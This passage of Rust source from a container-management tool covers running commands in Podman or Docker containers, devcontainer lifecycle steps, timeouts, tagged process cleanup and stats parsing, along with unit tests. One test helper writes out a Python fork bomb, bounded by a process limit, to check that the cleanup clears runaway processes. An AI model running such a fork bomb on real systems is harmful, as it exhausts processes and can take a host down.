        args.extend(["-v".into(), Mount::read_write(&self.project_dir, WORKDIR).relabel(Relabel::Shared).arg(selinux)]);
        for m in &p.mounts {
            args.extend(["-v".into(), m.arg(selinux)]);
        }
        if self.runtimes_enabled() {
            args.extend(["-v".into(), format!("{}:{}:ro", runtimes::MISE_VOLUME, runtimes::MISE_DIR)]);
        }
        args.extend(self.options.cpus.as_ref().map(|c| format!("--cpus={c}")));
        args.extend(self.options.network.as_ref().map(|n| format!("--network={n}")));
        if let Some((uid, gid)) = self.host_user() {
            // Podman maps the host user to the same uid; Docker has no
            // user namespace to set up.
            if self.engine() == Engine::Podman {
                args.push("--userns=keep-id".into());
            }
            args.extend(["--user".into(), format!("{uid}:{gid}"), "-e".into(), format!("HOME={HOST_USER_HOME}")]);
        }
        args.extend(["--workdir", WORKDIR, image].map(String::from));
        args.extend(KEEPALIVE.iter().map(|a| a.to_string()));
        args
    }

    fn cold_start(&self, progress: &dyn Fn(&str)) -> anyhow::Result<()> {
        progress(&format!("Starting a container for {}", self.project_dir.to_string_lossy()));
        if let Some(w) = self.engine_warning() {
            progress(&format!("Warning: {w}"));
        }
        if let Some(e) = &self.spec_error {
            progress(&format!("{e}; its packages are left out."));
        }
        self.report_devcontainer(progress);
        let image = self.build_image(progress)?;

        // A bind mount needs its host side to exist.
        for m in &self.profile.mounts {
            let _ = std::fs::create_dir_all(&m.host);
        }
        let args = self.run_args(&image);
        self.run_engine(&args.iter().map(String::as_str).collect::<Vec<_>>())?;
        self.setup_host_user();
        self.run_after_start();
        if let Some(dc) = self.profile.active_devcontainer() {
            self.run_lifecycle("create commands", &dc.on_create, progress);
            self.run_lifecycle("postStartCommand", &dc.post_start, progress);
        }
        Ok(())
    }

    /// Say what of the devcontainer.json is used, ignored, or waiting for
    /// trust.
    fn report_devcontainer(&self, progress: &dyn Fn(&str)) {
        let Some(dc) = &self.profile.devcontainer else { return };
        if self.profile.active_devcontainer().is_none() {
            progress(&format!(
                "{} runs scripts that need your trust ({}); using Urithiru's base until then.",
                dc.file.display(),
                dc.trust_summary().join("; ")
            ));
            return;
        }
        progress(&format!("Using {}.", dc.file.display()));
        for note in &dc.ignored {
            progress(&format!("devcontainer: {note}."));
        }
    }

    /// The devcontainer's environment, substituted against the image's own.
    fn devcontainer_env(&self, image: &str) -> Vec<String> {
        let Some(dc) = self.profile.active_devcontainer() else { return Vec::new() };
        let image_env: std::collections::BTreeMap<String, String> = self
            .cmd()
            .args(["image", "inspect", "--format", "{{json .Config.Env}}", image])
            .output()
            .ok()
            .and_then(|o| serde_json::from_slice::<Vec<String>>(&o.stdout).ok())
            .unwrap_or_default()
            .into_iter()
            .filter_map(|kv| kv.split_once('=').map(|(k, v)| (k.to_string(), v.to_string())))
            .collect();
        dc.env
            .iter()
            .filter_map(|(k, v)| devcontainer::substitute(v, &image_env, &self.project_dir).map(|v| format!("{k}={v}")))
            .collect()
    }

    /// Run a devcontainer's lifecycle commands, in `/workspace`, each
    /// bounded at 30 minutes. A failure is reported, not fatal.
    fn run_lifecycle(&self, which: &str, commands: &[devcontainer::Command], progress: &dyn Fn(&str)) {
        for c in commands {
            let script = match c {
                devcontainer::Command::Shell(s) => s.clone(),
                devcontainer::Command::Argv(a) => a.iter().map(|x| shell_quote(x)).collect::<Vec<_>>().join(" "),
            };
            progress(&format!("Running the devcontainer's {which}..."));
            let wrapped = format!("cd {WORKDIR} && timeout -s KILL 1800 bash -c {}", shell_quote(&script));
            match self.exec_sync(&wrapped) {
                Ok(out) if out.success() => {}
                Ok(out) => progress(&format!("The devcontainer's {which} failed: {}", out.error_text())),
                Err(e) => progress(&format!("The devcontainer's {which} failed: {e}")),
            }
        }
    }

    /// The profile's after-start commands. Failures are ignored: they set up
    /// conveniences (keys, git identity), not the container itself.
    fn run_after_start(&self) {
        for cmd in &self.profile.after_start {
            let _ = self.exec_raw(cmd);
        }
    }

    // -----------------------------------------------------------------------
    // Command execution
    // -----------------------------------------------------------------------

    /// Run `cmd` with `/bin/bash -c` in the container, blocking.
    pub fn exec_sync(&self, cmd: &str) -> std::io::Result<ExecOutput> {
        let mut c = self.cmd();
        c.arg("exec");
        for e in self.resources().job_env() {
            c.arg("--env").arg(e);
        }
        c.args([&self.name, "/bin/bash", "-c", cmd]).output().map(ExecOutput::from_output)
    }

    /// Like `exec_sync`, but a non-zero exit is an error carrying
    /// `Error (Exit N): ...`. Used by setup steps and workflows.
    pub fn exec_raw(&self, cmd: &str) -> anyhow::Result<String> {
        let out = self.exec_sync(cmd)?;
        if out.success() {
            Ok(out.stdout)
        } else {
            anyhow::bail!("{}", out.error_text())
        }
    }

    /// Run a program (not a shell string) in the container with extra
    /// environment variables, returning raw output bytes.
    pub fn exec_program(&self, env: &[(&str, &str)], argv: &[&str]) -> std::io::Result<Output> {
        let mut cmd = self.cmd();
        cmd.arg("exec");
        for (k, v) in env {
            cmd.arg("--env").arg(format!("{k}={v}"));
        }
        cmd.arg(&self.name).args(argv).output()
    }

    /// Run `cmd` with `/bin/bash -c` in the container. stdout and stderr are
    /// drained concurrently (reading them one after the other deadlocks once
    /// the unread pipe fills its ~64 KB buffer). The process is killed on
    /// timeout or cancellation.
    pub async fn exec(
        &self,
        cmd: &str,
        timeout: Duration,
        cancel: &CancellationToken,
    ) -> Result<ExecOutput, ExecError> {
        let tag = new_exec_tag();
        let mut child = self
            .tagged_exec(&tag)
            .args(["--workdir", &self.workdir, &self.name])
            // Killing the host-side podman client doesn't stop the process
            // in the container: on timeout or cancel the tagged processes
            // are killed, and `timeout` bounds them in case that fails.
            .args(wrapped_exec())
            .args(["timeout", "-s", "KILL", &in_container_limit(timeout)])
            .args(["/bin/bash", "-c", cmd])
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .kill_on_drop(true)
            .spawn()
            .map_err(ExecError::Spawn)?;

        let mut stdout_pipe = child.stdout.take().expect("piped stdout");
        let mut stderr_pipe = child.stderr.take().expect("piped stderr");

        async fn read_all(pipe: &mut (impl AsyncReadExt + Unpin)) -> String {
            let mut buf = Vec::new();
            let _ = pipe.read_to_end(&mut buf).await;
            String::from_utf8_lossy(&buf).into_owned()
        }

        tokio::select! {
            result = tokio::time::timeout(timeout, async {
                let (stdout, stderr) =
                    tokio::join!(read_all(&mut stdout_pipe), read_all(&mut stderr_pipe));
                let status = child.wait().await;
                (stdout, stderr, status)
            }) => match result {
                Ok((stdout, mut stderr, Ok(status))) => {
                    let (start, end) = take_oom_line(&mut stderr, &tag);
                    let oom_kills = urithiru_core::oom_kills_during(start, end, self.oom_baseline());
                    Ok(ExecOutput { stdout, stderr, code: status.code(), oom_kills })
                }
                Ok((_, _, Err(e))) => Err(ExecError::Wait(e)),
                Err(_) => {
                    let _ = child.kill().await;
                    self.kill_tagged(&tag).await;
                    Err(ExecError::TimedOut(timeout))
                }
            },
            _ = cancel.cancelled() => {
                let _ = child.kill().await;
                self.kill_tagged(&tag).await;
                Err(ExecError::Cancelled)
            }
        }
    }

    /// A long-running process in the container that talks over its stdin
    /// and stdout (an MCP server): `exec -i` with these environment
    /// variables, in the project directory. The caller pipes and spawns it.
    pub fn interactive(&self, argv: &[&str], env: &[(String, String)]) -> tokio::process::Command {
        let mut cmd = self.async_cmd();
        cmd.arg("exec").arg("-i");
        // `--env NAME` takes the value from the engine client's environment, so a
        // token never appears on a command line (`ps` would show it).
        for (k, v) in env {
            cmd.arg("--env").arg(k).env(k, v);
        }
        cmd.args(["--workdir", &self.workdir, &self.name]).args(argv);
        cmd
    }

    /// Run `argv` (no shell) in the container, in the project directory,
    /// feeding it `stdin` when given. Output is drained concurrently; the
    /// process is killed on timeout or cancellation.
    pub async fn exec_argv(
        &self,
        argv: &[&str],
        stdin: Option<&[u8]>,
        timeout: Duration,
        cancel: &CancellationToken,
    ) -> Result<RawOutput, ExecError> {
        use tokio::io::AsyncWriteExt;
        let tag = new_exec_tag();
        let mut cmd = self.tagged_exec(&tag);
        if stdin.is_some() {
            cmd.arg("-i");
        }
        let mut child = cmd
            .args(["--workdir", &self.workdir, &self.name])
            .args(wrapped_exec())
            .args(["timeout", "-s", "KILL", &in_container_limit(timeout)])
            .args(argv)
            .stdin(if stdin.is_some() { Stdio::piped() } else { Stdio::null() })
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .kill_on_drop(true)
            .spawn()
            .map_err(ExecError::Spawn)?;

        let input = stdin.map(|b| b.to_vec());
        let mut stdin_pipe = child.stdin.take();
        let mut stdout_pipe = child.stdout.take().expect("piped stdout");
        let mut stderr_pipe = child.stderr.take().expect("piped stderr");

        let work = async {
            let feed = async {
                if let (Some(pipe), Some(bytes)) = (stdin_pipe.as_mut(), input.as_deref()) {
                    let _ = pipe.write_all(bytes).await;
                }
                drop(stdin_pipe.take());
            };
            let read_out = async {
                let mut buf = Vec::new();
                let _ = stdout_pipe.read_to_end(&mut buf).await;
                buf
            };
            let read_err = async {
                let mut buf = Vec::new();
                let _ = stderr_pipe.read_to_end(&mut buf).await;
                String::from_utf8_lossy(&buf).into_owned()
            };
            let ((), stdout, stderr) = tokio::join!(feed, read_out, read_err);
            (stdout, stderr, child.wait().await)
        };
        let result = tokio::select! {
            result = tokio::time::timeout(timeout, work) => match result {
                Ok((stdout, mut stderr, Ok(status))) => {
                    take_oom_line(&mut stderr, &tag);
                    Ok(RawOutput { stdout, stderr, code: status.code() })
                }
                Ok((_, _, Err(e))) => Err(ExecError::Wait(e)),
                Err(_) => Err(ExecError::TimedOut(timeout)),
            },
            _ = cancel.cancelled() => Err(ExecError::Cancelled),
        };
        if matches!(result, Err(ExecError::TimedOut(_) | ExecError::Cancelled)) {
            // `work` holds the child; dropping it kills the podman client.
            self.kill_tagged(&tag).await;
        }
        result
    }

    /// `exec` with the build-job variables and `URITHIRU_EXEC=<tag>` in
    /// the environment.
    fn tagged_exec(&self, tag: &str) -> tokio::process::Command {
        let mut cmd = self.async_cmd();
        cmd.arg("exec");
        for e in self.resources().job_env() {
            cmd.arg("--env").arg(e);
        }
        cmd.arg("--env").arg(format!("{EXEC_TAG}={tag}"));
        cmd
    }

    /// Kill every process an exec tagged `tag` started. Bounded, so a stuck
    /// podman can't hold up the caller for long.
    async fn kill_tagged(&self, tag: &str) {
        let run = self.async_cmd()
            .args(["exec", &self.name, "/bin/sh", "-c", &kill_tagged_script(tag)])
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .kill_on_drop(true)
            .status();
        let _ = tokio::time::timeout(Duration::from_secs(10), run).await;
    }

    /// Out-of-memory kills in the container since it started.
    fn read_oom_kills(&self) -> Option<u64> {
        let out = self.cmd().args(["exec", &self.name, "/bin/sh", "-c", OOM_EVENTS_CMD]).output().ok()?;
        parse_oom_kills(&String::from_utf8_lossy(&out.stdout))
    }

    /// The kill count read after this client's latest start, if it could be.
    fn oom_baseline(&self) -> Option<u64> {
        let seen = self.oom_seen.load(std::sync::atomic::Ordering::Relaxed);
        (seen != u64::MAX).then_some(seen)
    }

    // -----------------------------------------------------------------------
    // Stats
    // -----------------------------------------------------------------------

    /// CPU and memory use, or None if the container is stopped or the
    /// engine fails.
    pub fn stats(&self) -> Option<ContainerStats> {
        let out = self
            .cmd()
            .args(["stats", "--no-stream", "--format", self.engine().stats_format(), &self.name])
            .output()
            .ok()?;
        if !out.status.success() {
            return None;
        }
        parse_stats(&String::from_utf8_lossy(&out.stdout))
    }
}

/// `stats` JSON: Podman's array, or Docker's object per line (the first is
/// used). `MemUsage` looks like `123.4MB / 2GB` or `123.4MiB / 1.9GiB`.
fn parse_stats(text: &str) -> Option<ContainerStats> {
    let text = text.trim();
    let value: serde_json::Value = serde_json::from_str(text)
        .or_else(|_| serde_json::from_str(text.lines().next().unwrap_or("")))
        .ok()?;
    let item = if value.is_array() { value.get(0)? } else { &value };
    let cpu = item["CPUPerc"]
        .as_str()
        .and_then(|s| s.trim().trim_end_matches('%').parse::<f64>().ok())
        .unwrap_or(0.0);
    let mem = item["MemUsage"].as_str().unwrap_or("");
    let mut parts = mem.split('/');
    Some(ContainerStats {
        cpu_percent: cpu,
        mem_usage_mb: parse_mem_str(parts.next().unwrap_or("")),
        mem_limit_mb: parse_mem_str(parts.next().unwrap_or("")),
    })
}

/// A memory figure from `stats` in MB: Podman's `2GB`, `512kB`, Docker's
/// `1.9GiB`, `512KiB`, or plain bytes `12B`. 0 when it can't be read.
fn parse_mem_str(s: &str) -> f64 {
    let s = s.trim();
    let num_end = s.find(|c: char| !(c.is_ascii_digit() || c == '.')).unwrap_or(s.len());
    let (n, unit) = s.split_at(num_end);
    let scale = match unit.trim().to_ascii_lowercase().as_str() {
        "tb" | "tib" => 1024.0 * 1024.0,
        "gb" | "gib" => 1024.0,
        "mb" | "mib" => 1.0,
        "kb" | "kib" => 1.0 / 1024.0,
        "b" => 1.0 / (1024.0 * 1024.0),
        _ => return 0.0,
    };
    n.parse::<f64>().unwrap_or(0.0) * scale
}

/// Prints the container's cgroup memory events (v2, else v1).
const OOM_EVENTS_CMD: &str =
    "cat /sys/fs/cgroup/memory.events 2>/dev/null || cat /sys/fs/cgroup/memory/memory.oom_control 2>/dev/null";

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_podman_memory_strings() {
        assert_eq!(parse_mem_str("2GB"), 2048.0);
        assert_eq!(parse_mem_str(" 123.5MB "), 123.5);
        assert_eq!(parse_mem_str("512kB"), 0.5);
        assert_eq!(parse_mem_str("?"), 0.0);
    }

    #[test]
    fn parses_docker_memory_strings() {
        assert_eq!(parse_mem_str("1.5GiB"), 1536.0);
        assert_eq!(parse_mem_str("123.5MiB"), 123.5);
        assert_eq!(parse_mem_str("512KiB"), 0.5);
        assert_eq!(parse_mem_str("1048576B"), 1.0);
        assert_eq!(parse_mem_str("MiB"), 0.0);
    }

    #[test]
    fn parses_both_engines_stats() {
        let podman = r#"[{"CPUPerc":"12.50%","MemUsage":"100MB / 2GB"}]"#;
        let s = parse_stats(podman).unwrap();
        assert_eq!((s.cpu_percent, s.mem_usage_mb, s.mem_limit_mb), (12.5, 100.0, 2048.0));
        let docker = "{\"CPUPerc\":\"3.25%\",\"MemUsage\":\"50MiB / 1GiB\"}\n";
        let s = parse_stats(docker).unwrap();
        assert_eq!((s.cpu_percent, s.mem_usage_mb, s.mem_limit_mb), (3.25, 50.0, 1024.0));
        assert!(parse_stats("").is_none());
        assert!(parse_stats("[]").is_none());
    }

    #[test]
    fn parses_engine_names() {
        assert_eq!(Engine::parse(" Docker "), Some(Engine::Docker));
        assert_eq!(Engine::parse("podman"), Some(Engine::Podman));
        assert_eq!(Engine::parse("auto"), None);
        assert_eq!(Engine::Docker.to_string(), "docker");
    }

    /// A stand-in engine: logs each call's arguments to `log` and answers
    /// the queries a start makes.
    #[cfg(unix)]
    fn fake_engine(dir: &Path) -> (PathBuf, PathBuf) {
        use std::os::unix::fs::PermissionsExt;
        let log = dir.join("calls.log");
        let bin = dir.join("engine");
        let script = format!(
            r#"#!/bin/sh
echo "$*" >> '{log}'
case "$*" in
  "info --format {{{{.MemTotal}}}} {{{{.NCPU}}}}") echo "8589934592 4" ;;
  "info --format {{{{.Host.MemTotal}}}} {{{{.Host.CPUs}}}}") echo "4294967296 2" ;;
  "info --format {{{{.SecurityOptions}}}}") echo "[name=seccomp,profile=builtin]" ;;
  "inspect --format {{{{.Id}}}} "*) echo "abc123" ;;
  "inspect --format {{{{range .Mounts}}}}"*) [ -f '{dir}/legacy.src' ] && cat '{dir}/legacy.src' ;;
  "stats --no-stream --format {{{{json .}}}} "*) echo '{{"CPUPerc":"1.00%","MemUsage":"10MiB / 6GiB"}}' ;;
  "info --format {{{{.Architecture}}}}") echo "aarch64" ;;
  "info --format {{{{.Host.Arch}}}}") echo "arm64" ;;
  "image inspect "*) [ -f '{dir}/no-images' ] && exit 1 ;;
  "inspect --format {{{{index .Config.Labels"*) [ -f '{dir}/label' ] && cat '{dir}/label' ;;
  "start "*) [ -f '{dir}/start-fails' ] && {{ echo "cannot start" >&2; exit 125; }} ;;
  "build "*) cat "$5" >> '{log}' ;;
  "exec "*"mise ls --current --json"*) [ -f '{dir}/mise.json' ] && cat '{dir}/mise.json' ;;
  "exec "*"check "*) [ -f '{dir}/check.out' ] && cat '{dir}/check.out' ;;
  "run --rm --user 0 "*) [ -f '{dir}/installer.out' ] && cat '{dir}/installer.out' ;;
esac
exit 0
"#,
            log = log.display(),
            dir = dir.display()
        );
        std::fs::write(&bin, script).unwrap();
        std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).unwrap();
        (bin, log)
    }

    #[cfg(unix)]
    #[test]
    fn docker_gets_its_own_info_image_and_stats_commands() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, log) = fake_engine(dir.path());
        let project = dir.path().join("proj");
        std::fs::create_dir(&project).unwrap();
        let profile = Profile::new("demo", dir.path().join("marker"));
        let c = Container::new(&project, profile).with_engine_binary(Engine::Docker, &bin);
        assert_eq!(c.engine(), Engine::Docker);
        // 75% of the 8 GiB Docker reports, and its 4 CPUs.
        assert_eq!(c.resources(), Resources { memory_mb: 6144, cpus: 4, jobs: 4 });

        let mut msgs = Vec::new();
        let progress = std::cell::RefCell::new(&mut msgs);
        c.start_or_resume(false, &|m| progress.borrow_mut().push(m.to_string())).unwrap();
        let calls = std::fs::read_to_string(&log).unwrap();
        let base = image_plan(&Profile::new("demo", "/m"), "arm64").0;
        assert!(calls.contains(&format!("image inspect --format {{{{.Id}}}} {base}")), "{calls}");
        assert!(!calls.contains("image exists"), "{calls}");
        assert!(calls.lines().any(|l| l.starts_with("run -d --name demo-")), "{calls}");
        // Rootful Docker is called out on Linux, where it matters.
        let warned = msgs.iter().any(|m| m.contains("Docker is running as root"));
        assert_eq!(warned, cfg!(target_os = "linux"), "{msgs:?}");

        let s = c.stats().unwrap();
        assert_eq!((s.mem_usage_mb, s.mem_limit_mb), (10.0, 6144.0));
    }

    #[cfg(unix)]
    #[test]
    fn podman_keeps_its_commands() {
        let dir = tempfile::tempdir().unwrap();
        let (bin, _) = fake_engine(dir.path());
        let c = Container::new(dir.path(), Profile::new("demo", dir.path().join("marker"))).with_podman(&bin);
        assert_eq!(c.engine(), Engine::Podman);
        assert_eq!(c.resources(), Resources { memory_mb: 3072, cpus: 2, jobs: 2 });
        assert_eq!(c.engine_warning(), None);
    }

    #[test]
    fn parses_memory_sizes() {
        assert_eq!(parse_size_mb("4g"), Some(4096));
        assert_eq!(parse_size_mb("4GB"), Some(4096));
        assert_eq!(parse_size_mb("512m"), Some(512));
        assert_eq!(parse_size_mb("1.5g"), Some(1536));
        assert_eq!(parse_size_mb("2147483648"), Some(2048));
        assert_eq!(parse_size_mb("auto"), None);
        assert_eq!(parse_size_mb("0g"), None);
        assert_eq!(parse_size_mb(""), None);
    }

    fn opts(memory: &str, cpus: Option<&str>) -> ContainerOptions {
        ContainerOptions { network: None, memory: memory.into(), cpus: cpus.map(Into::into), run_as: RunAs::Auto }
    }

    const GIB: u64 = 1024 * 1024 * 1024;

    #[test]
    fn auto_memory_is_a_share_of_podmans() {
        // podman's VM on a Mac: 4 GiB, 5 CPUs.
        let r = Resources::plan(&opts("auto", None), Some((4 * GIB, 5)));
        assert_eq!(r, Resources { memory_mb: 3072, cpus: 5, jobs: 3 });
        // A bigger VM: jobs follow the CPUs once memory allows.
        let r = Resources::plan(&opts("auto", None), Some((16 * GIB, 8)));
        assert_eq!(r, Resources { memory_mb: 12288, cpus: 8, jobs: 8 });
        // Without podman's figures, the old 2g.
        let r = Resources::plan(&opts("auto", None), None);
        assert_eq!(r, Resources { memory_mb: 2048, cpus: 2, jobs: 2 });
    }

    #[test]
    fn explicit_limits_win_and_jobs_fit_them() {
        let r = Resources::plan(&opts("2g", Some("4")), Some((16 * GIB, 8)));
        assert_eq!(r, Resources { memory_mb: 2048, cpus: 4, jobs: 2 });
        let r = Resources::plan(&opts("512m", Some("1.5")), Some((16 * GIB, 8)));
        assert_eq!(r, Resources { memory_mb: 512, cpus: 2, jobs: 1 });
        // More CPUs than podman has can't be used.
        let r = Resources::plan(&opts("64g", Some("32")), Some((16 * GIB, 8)));
        assert_eq!(r.cpus, 8);
        assert_eq!(r.jobs, 8);
    }

    #[test]
    fn job_env_names_the_usual_tools() {
        let r = Resources { memory_mb: 3072, cpus: 5, jobs: 3 };
        assert_eq!(r.job_env(), ["CARGO_BUILD_JOBS=3", "MAKEFLAGS=-j3", "CMAKE_BUILD_PARALLEL_LEVEL=3"]);
        assert_eq!(r.memory_text(), "3.0 GB");
        assert_eq!(r.jobs_text(), "3 build jobs");
        let small = Resources { memory_mb: 256, cpus: 1, jobs: 1 };
        assert_eq!((small.memory_text().as_str(), small.jobs_text().as_str()), ("256 MB", "1 build job"));
    }

    #[test]
    fn label_records_the_worked_out_memory() {
        let r = Resources { memory_mb: 3072, cpus: 5, jobs: 3 };
        assert_eq!(opts("auto", None).label(&r), "memory=3072m;cpus=;network=");
    }

    #[test]
    fn reads_oom_kill_counts() {
        let v2 = "low 0\nhigh 0\nmax 12\noom 3\noom_kill 2\noom_group_kill 0\n";
        assert_eq!(parse_oom_kills(v2), Some(2));
        let v1 = "oom_kill_disable 0\nunder_oom 0\noom_kill 7\n";
        assert_eq!(parse_oom_kills(v1), Some(7));
        assert_eq!(parse_oom_kills(""), None);
    }

    /// Runs `script` for real on the host, where there is a /proc: a
    /// tagged process in its own session dies, an untagged one lives.
    #[cfg(target_os = "linux")]
    fn kills_only_tagged_processes(script: fn(&str) -> String) {
        use std::process::Command;
        let tag = new_exec_tag();
        let mut tagged = Command::new("setsid")
            .args(["sleep", "600"])
            .env(EXEC_TAG, &tag)
            .spawn()
            .unwrap();
        // Long enough to outlive a slow scan on a busy machine (CI took 40 s).
        let mut other = Command::new("sleep").arg("600").env(EXEC_TAG, "someone-else").spawn().unwrap();
        std::thread::sleep(Duration::from_millis(100));
        let st = run_scan(&script(&tag), Duration::from_secs(300));
        let _ = std::fs::remove_file(format!("{TOMBSTONE_PREFIX}{tag}"));
        let st = st.expect("the scan was still running after 300 s");
        assert!(st.success(), "{st}");
        let status = tagged.wait().unwrap();
        assert!(!status.success(), "the tagged process should have been killed");
        let other_status = other.try_wait().unwrap();
        let _ = other.kill();
        let _ = other.wait();
        assert!(other_status.is_none(), "the untagged one should still run, but it ended: {other_status:?}");
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn kill_script_kills_tagged_processes_even_in_another_session() {
        kills_only_tagged_processes(kill_tagged_script);
    }

    /// The pidfd scan itself works here (it exits 0, so the shell scan
    /// didn't take over).
    #[cfg(target_os = "linux")]
    #[test]
    fn the_pidfd_scan_kills_only_tagged_processes() {
        kills_only_tagged_processes(pidfd_scan);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn the_shell_scan_kills_only_tagged_processes() {
        kills_only_tagged_processes(shell_scan);
    }

    /// Where there are no pidfds, the pidfd scan gives up before killing
    /// anything, so the shell scan takes over.
    #[cfg(not(target_os = "linux"))]
    #[test]
    fn without_pidfds_the_pidfd_scan_gives_way() {
        let Ok(st) = std::process::Command::new("/bin/sh").args(["-c", &pidfd_scan("0-0-0")]).status() else { return };
        assert_eq!(st.code(), Some(3), "it gave up, rather than failing some other way");
    }

    /// Runs `argv` behind the tombstone check, as an exec tagged `tag` would.
    fn run_checked(tag: &str, argv: &[&str]) -> std::process::Output {
        let [sh, c, script, name] = wrapped_exec();
        std::process::Command::new(sh).args([c, script, name]).args(argv).env(EXEC_TAG, tag).output().unwrap()
    }

    /// P7: an exec the engine starts only after its cleanup ran never runs
    /// its command.
    #[test]
    fn a_command_started_after_its_cleanup_never_runs() {
        let tag = new_exec_tag();
        let dir = tempfile::tempdir().unwrap();
        let ran = dir.path().join("ran");
        let st = std::process::Command::new("/bin/sh").args(["-c", &kill_tagged_script(&tag)]).status().unwrap();
        assert!(st.success());
        let out = run_checked(&tag, &["touch", ran.to_str().unwrap()]);
        let _ = std::fs::remove_file(format!("{TOMBSTONE_PREFIX}{tag}"));
        assert_eq!(out.status.code(), Some(137));
        assert!(!ran.exists(), "the command ran after its cleanup");
    }

    /// Without a tombstone the wrapper is invisible once its stderr line is
    /// taken off: arguments, output and exit code pass through.
    #[test]
    fn the_wrapper_passes_the_command_through() {
        let tag = new_exec_tag();
        let out = run_checked(&tag, &["sh", "-c", "printf '%s|' \"$@\"; echo err >&2; exit 3", "sh", "a b", "$HOME"]);
        assert_eq!(out.status.code(), Some(3));
        assert_eq!(String::from_utf8_lossy(&out.stdout), "a b|$HOME|");
        let mut stderr = String::from_utf8_lossy(&out.stderr).into_owned();
        assert!(stderr.contains(&format!("{OOM_LINE}{tag} ")), "{stderr}");
        let (start, end) = take_oom_line(&mut stderr, &tag);
        assert_eq!(stderr, "err\n");
        // Where the cgroup's count is readable (Linux), both reads see it.
        assert_eq!(start.is_some(), end.is_some(), "{start:?} {end:?}");
    }

    #[test]
    fn the_oom_line_is_read_and_taken_off() {
        let take = |s: &str| {
            let mut s = s.to_string();
            let counts = take_oom_line(&mut s, "1-2-3");
            (s, counts)
        };
        assert_eq!(take("err\n\nURITHIRU_OOM:1-2-3 4 6\n"), ("err\n".into(), (Some(4), Some(6))));
        assert_eq!(take("err\nURITHIRU_OOM:1-2-3 4 6\n"), ("err".into(), (Some(4), Some(6))));
        assert_eq!(take("\nURITHIRU_OOM:1-2-3 4 6\n"), ("".into(), (Some(4), Some(6))));
        assert_eq!(take("\nURITHIRU_OOM:1-2-3  \n"), ("".into(), (None, None)), "counts that couldn't be read");
        // Output a backgrounded process wrote after the line stays.
        assert_eq!(take("\nURITHIRU_OOM:1-2-3 4 6\nlate\n"), ("late\n".into(), (Some(4), Some(6))));
        assert_eq!(take("\nURITHIRU_OOM:1-2-3 4 6"), ("".into(), (Some(4), Some(6))));
        // Another exec's line, or none, is left alone.
        assert_eq!(take("\nURITHIRU_OOM:9-9-9 4 6\n"), ("\nURITHIRU_OOM:9-9-9 4 6\n".into(), (None, None)));
        assert_eq!(take("plain\n"), ("plain\n".into(), (None, None)));
    }

    /// P7: processes a command forks while `script` scans are killed too.
    /// A single scan misses every child forked after it listed `/proc`.
    #[cfg(target_os = "linux")]
    fn forked_processes_are_all_killed(script: fn(&str) -> String) {
        use std::process::Command;
        let tag = new_exec_tag();
        let tagged = |tag: &str| -> Vec<i32> {
            let want = format!("{EXEC_TAG}={tag}");
            std::fs::read_dir("/proc")
                .unwrap()
                .filter_map(|e| {
                    let e = e.ok()?;
                    let pid: i32 = e.file_name().to_str()?.parse().ok()?;
                    let env = std::fs::read(e.path().join("environ")).ok()?;
                    env.split(|b| *b == 0).any(|v| v == want.as_bytes()).then_some(pid)
                })
                .collect()
        };
        let mut forker = Command::new("setsid")
            .args(["sh", "-c", "while :; do sleep 30 & done"])
            .env(EXEC_TAG, &tag)
            .spawn()
            .unwrap();
        std::thread::sleep(Duration::from_millis(300));
        let st = run_scan(&script(&tag), Duration::from_secs(300));
        let _ = forker.wait();
        let _ = std::fs::remove_file(format!("{TOMBSTONE_PREFIX}{tag}"));
        let left = tagged(&tag);
        for pid in &left {
            // SAFETY: a signal to a pid this test's own command started.
            unsafe { libc::kill(*pid, libc::SIGKILL) };
        }
        let st = st.expect("the scan was still running after 300 s");
        assert!(st.success(), "{st}");
        assert!(left.is_empty(), "tagged processes survived the cleanup: {left:?}");
    }

    /// Runs a cleanup script, killing it if it's still running after
    /// `limit`: a scan that can't keep up would otherwise run on and hang the
    /// test. It's not a speed test: on a busy CI runner the shell scan has
    /// taken over 60 s against a loop that forks without pause.
    #[cfg(target_os = "linux")]
    fn run_scan(script: &str, limit: Duration) -> Option<std::process::ExitStatus> {
        let mut scan = std::process::Command::new("/bin/sh").args(["-c", script]).spawn().unwrap();
        let deadline = std::time::Instant::now() + limit;
        loop {
            if let Some(st) = scan.try_wait().unwrap() {
                return Some(st);
            }
            if std::time::Instant::now() > deadline {
                let _ = scan.kill();
                let _ = scan.wait();
                return None;
            }
            std::thread::sleep(Duration::from_millis(100));
        }
    }

    /// The pids of live processes tagged `tag`.
    #[cfg(target_os = "linux")]
    fn tagged_pids(tag: &str) -> Vec<i32> {
        let want = format!("{EXEC_TAG}={tag}");
        std::fs::read_dir("/proc")
            .unwrap()
            .filter_map(|e| {
                let e = e.ok()?;
                let pid: i32 = e.file_name().to_str()?.parse().ok()?;
                let env = std::fs::read(e.path().join("environ")).ok()?;
                env.split(|b| *b == 0).any(|v| v == want.as_bytes()).then_some(pid)
            })
            .collect()
    }

    /// P7: a fork bomb, every process of which forks without end, is
    /// cleared: stopped processes can't fork. Bounded by a process limit
    /// (bash's `ulimit -u`, a little above this user's processes); root
    /// ignores that limit, so it's skipped as root. A scan that kills at once
    /// loses to it: each kill frees a slot the bomb refills
    /// (`tests/proc_sim.rs`).
    ///
    /// The tests that call this are ignored: `ulimit -u` caps the whole
    /// user, so while the bomb runs nothing else of that user can fork. On a
    /// CI runner that's the runner itself, and one run lost its runner.
    /// `scripts/fork-bomb-tests.sh` runs them in a container with a pids
    /// limit, as their own user.
    #[cfg(target_os = "linux")]
    fn a_fork_bomb_is_cleared(script: fn(&str) -> String) {
        use std::process::Command;
        // SAFETY: getuid has no preconditions.
        if unsafe { libc::getuid() } == 0 {
            eprintln!("skipped as root: the process limit wouldn't hold the bomb");
            return;
        }
        let tag = new_exec_tag();
        let bomb = "n=0; for d in /proc/[0-9]*; do [ -O \"$d\" ] && n=$((n + 1)); done; \
                    ulimit -u $((n + 300)); \
                    exec python3 -c 'import os\nwhile True:\n    try: os.fork()\n    except OSError: pass'";
        let mut child = Command::new("setsid").args(["bash", "-c", bomb]).env(EXEC_TAG, &tag).spawn().unwrap();
        std::thread::sleep(Duration::from_millis(1000));
